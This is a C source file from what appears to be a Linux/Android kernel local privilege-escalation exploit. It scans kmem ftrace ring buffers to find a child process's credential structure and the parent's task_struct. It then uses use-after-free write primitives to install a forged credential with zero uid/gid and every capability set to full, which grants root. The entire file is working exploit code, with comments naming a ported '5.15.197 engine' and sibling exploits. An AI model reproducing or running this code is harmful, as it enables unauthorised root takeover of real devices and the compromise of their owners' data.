/*
 * Credential discovery and the uid-0 patch.
 *
 * The same kmem ring layout wacom-native / timer-native use on 6.1:
 *
 *   kmem_cache_alloc: [pid-4] [site] [ptr] [req] [alloc]
 *
 * A fork+exec child leaves its committed cred (prepare_creds, req 0xb8,
 * alloc 0xc0) in the ring under the child's pid; the task_struct comes from
 * the parent's fork() (dup_task_struct, req/alloc 0x1500..0x1780) under the
 * parent's pid.  The child blocks before exec until the parent turns tracing
 * on, so both records are inside one clean window.
 */
#include "histogram.h"

int scan_cred(const unsigned char *b, size_t n, int pid,
              unsigned long long *site_out, unsigned long long *ptr_out)
{
    int found = 0;

    for (size_t i = 16; i + 24 <= n; i += 4) {
        unsigned long long ptr, site;

        if (u32le(b, i - 12) != (unsigned)pid)
            continue;
        ptr = u64le(b, i);
        if (!is_kernel_ptr(ptr) || u64le(b, i + 8) != CRED_REQ_SIZE ||
            u64le(b, i + 16) != CRED_ALLOC_SIZE)
            continue;
        site = u64le(b, i - 8);
        if (!is_kernel_ptr(site))
            continue;
        if (!found) {
            *site_out = site;
            *ptr_out = ptr;
        }
        found++;
    }
    return found;
}

static int task_alloc_size(unsigned long long v)
{
    return v >= TASK_ALLOC_BYTES && v <= TASK_ALLOC_MAX;
}

int scan_task(const unsigned char *b, size_t n, int pid,
              unsigned long long *out)
{
    int found = 0;

    for (size_t i = 8; i + 32 <= n; i += 4) {
        unsigned long long site, ptr, req, alloc;

        if (u32le(b, i - 4) != (unsigned)pid)
            continue;
        site = u64le(b, i);
        if ((site & 0x1fffffULL) != TASK_SITE_LOW21)
            continue;
        ptr = u64le(b, i + 8);
        req = u64le(b, i + 16);
        alloc = u64le(b, i + 24);
        if (!is_kernel_ptr(ptr))
            continue;
        if (!task_alloc_size(req) && !task_alloc_size(alloc))
            continue;
        *out = ptr;
        found++;
    }
    return found;
}

/* Fork a child that blocks on fd 3, then execs `wait` (private committed cred). */
static pid_t spawn_wait_child(int cpu, int *go_w, int *st_r)
{
    int go[2] = { -1, -1 }, st[2] = { -1, -1 };
    pid_t p;

    if (pipe(go) != 0 || pipe(st) != 0) {
        if (go[0] >= 0) { close(go[0]); close(go[1]); }
        if (st[0] >= 0) { close(st[0]); close(st[1]); }
        return -1;
    }
    p = fork();
    if (p == 0) {
        int g2, s2;
        char ch;

        close(go[1]);
        close(st[0]);
        g2 = fcntl(go[0], F_DUPFD, 20);
        s2 = fcntl(st[1], F_DUPFD, 20);
        if (g2 < 0 || s2 < 0)
            _exit(125);
        close(go[0]);
        close(st[1]);
        dup2(g2, 3);
        close(g2);
        dup2(s2, 4);
        close(s2);
        pin_cpu(cpu);
        if (read(3, &ch, 1) != 1)
            _exit(126);
        {
            char *const av[] = { (char *)"/proc/self/exe", (char *)"wait", NULL };
            char *const ep[] = { (char *)"PATH=/system/bin:/system/xbin", NULL };

            execve("/proc/self/exe", av, ep);
        }
        _exit(127);
    }
    close(go[0]);
    close(st[1]);
    if (p < 0) {
        close(go[1]);
        close(st[0]);
        return -1;
    }
    *go_w = go[1];
    *st_r = st[0];
    return p;
}

int discover_cred(int cpu, unsigned char *raw, size_t cap,
                  pid_t *out_pid, int *out_go, int *out_st,
                  unsigned long long *out_cred, unsigned long long *out_task)
{
    for (int attempt = 0; attempt < 4; attempt++) {
        int go_w = -1, st_r = -1;
        pid_t p;
        unsigned long long site = 0, cred = 0, task = 0;
        int hello = 0, hits = 0;
        size_t nbytes = 0;

        trace_start();
        p = spawn_wait_child(cpu, &go_w, &st_r);
        if (p < 0) {
            trace_stop();
            return -1;
        }
        if (write(go_w, "A", 1) != 1)
            wlog("[!] cred: go write failed errno=%d\n", errno);
        usleep(50000);
        trace_stop();

        for (int c = 0; c < 8; c++) {
            long n = trace_read_cpu(c, raw, cap);

            if (n <= 0)
                continue;
            nbytes += (size_t)n;
            if (!cred)
                hits = scan_cred(raw, (size_t)n, (int)p, &site, &cred);
            if (!task)
                (void)scan_task(raw, (size_t)n, (int)getpid(), &task);
        }
        wlog("[cred] attempt=%d child=%d raw=%zu hits=%d cred=%#llx task=%#llx\n",
             attempt, (int)p, nbytes, hits, cred, task);
        if (cred) {
            struct pollfd pf = { .fd = st_r, .events = POLLIN };

            if (poll(&pf, 1, 2000) > 0 &&
                read(st_r, &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO) {
                wlog("[+] cred: child=%d cred=%#llx task=%#llx site_low=%#x\n",
                     (int)p, cred, task, (unsigned)(site & 0x1fffff));
                *out_pid = p;
                *out_go = go_w;
                *out_st = st_r;
                *out_cred = cred;
                *out_task = task;
                return 0;
            }
            wlog("[!] cred: heartbeat missing hello=%#x\n", hello);
        }
        close(go_w);
        close(st_r);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return -1;
}

/*
 * Fake credential install (ported from the 5.15.197 engine; two UAF writes):
 *
 *   cred.real  task->real_cred = pay + CRED_OFF
 *   cred.cred  task->cred      = pay + CRED_OFF
 *
 * The 0xB0-byte fake cred lives in the first write child's payload at
 * pay+CRED_OFF (0x400..0x4AF, the gap between the fake ftrace_event_field
 * and the payload strings) and stays alive because that child parks.  Its
 * uid/gid fields and securebits are zero, all five capability sets are
 * CAPFULL, and the old cred's LSM/user/user_ns/ucounts/group pointers are
 * copied so the task's existing refcounted objects stay valid (the old cred
 * is leaked, never put, exactly like the reference engine).
 */
int read_cred_refs(unsigned long long cred, struct cred_refs *out)
{
    unsigned char ob[40];

    if (!is_kernel_ptr(cred))
        return -1;
    if (kread_bytes(cred + CRED_SECURITY, ob, sizeof(ob)) != 0)
        return -1;
    memcpy(&out->security, ob + 0, 8);
    memcpy(&out->user, ob + (CRED_USER - CRED_SECURITY), 8);
    memcpy(&out->user_ns, ob + (CRED_USER_NS - CRED_SECURITY), 8);
    memcpy(&out->ucounts, ob + (CRED_UCOUNTS - CRED_SECURITY), 8);
    memcpy(&out->group, ob + (CRED_GROUP - CRED_SECURITY), 8);
    if (!is_kernel_ptr(out->security) || !is_kernel_ptr(out->user) ||
        !is_kernel_ptr(out->user_ns) || !is_kernel_ptr(out->ucounts) ||
        !is_kernel_ptr(out->group))
        return -1;
    return 0;
}

static void cput32(unsigned char *b, unsigned long off, unsigned int v)
{
    memcpy(b + off, &v, 4);
}

static void cput64(unsigned char *b, unsigned long off, unsigned long long v)
{
    memcpy(b + off, &v, 8);
}

int install_fake_cred(unsigned long long task, const struct cred_refs *r)
{
    unsigned char img[CRED_IMAGE_LEN];
    unsigned long long pay = 0, fake;

    if (!is_kernel_ptr(task)) {
        wlog("[!] cred: bad task %#llx\n", task);
        return -1;
    }
    memset(img, 0, sizeof(img));
    cput32(img, 0x00, 0x1000); /* usage */
    /* uid..fsgid (0x04..0x23) and securebits (0x24) stay zero */
    cput64(img, CRED_CAP_INH, CAPFULL);
    cput64(img, CRED_CAP_PERM, CAPFULL);
    cput64(img, CRED_CAP_EFF, CAPFULL);
    cput64(img, CRED_CAP_BSET, CAPFULL);
    cput64(img, CRED_CAP_AMB, CAPFULL);
    cput64(img, CRED_SECURITY, r->security);
    cput64(img, CRED_USER, r->user);
    cput64(img, CRED_USER_NS, r->user_ns);
    cput64(img, CRED_UCOUNTS, r->ucounts);
    cput64(img, CRED_GROUP, r->group);

    if (hist_write8_fakecred(task + TS_REAL_CRED, img, &pay,
                             "cred.real") != 0)
        return -1;
    fake = pay + CRED_OFF;
    if (hist_write8(task + TS_CRED, fake, "cred.cred", VERIFY_EXACT) != 0)
        return -1;
    wlog("[hist] cred: fake cred=%#llx in real_cred+cred\n", fake);
    return 0;
}
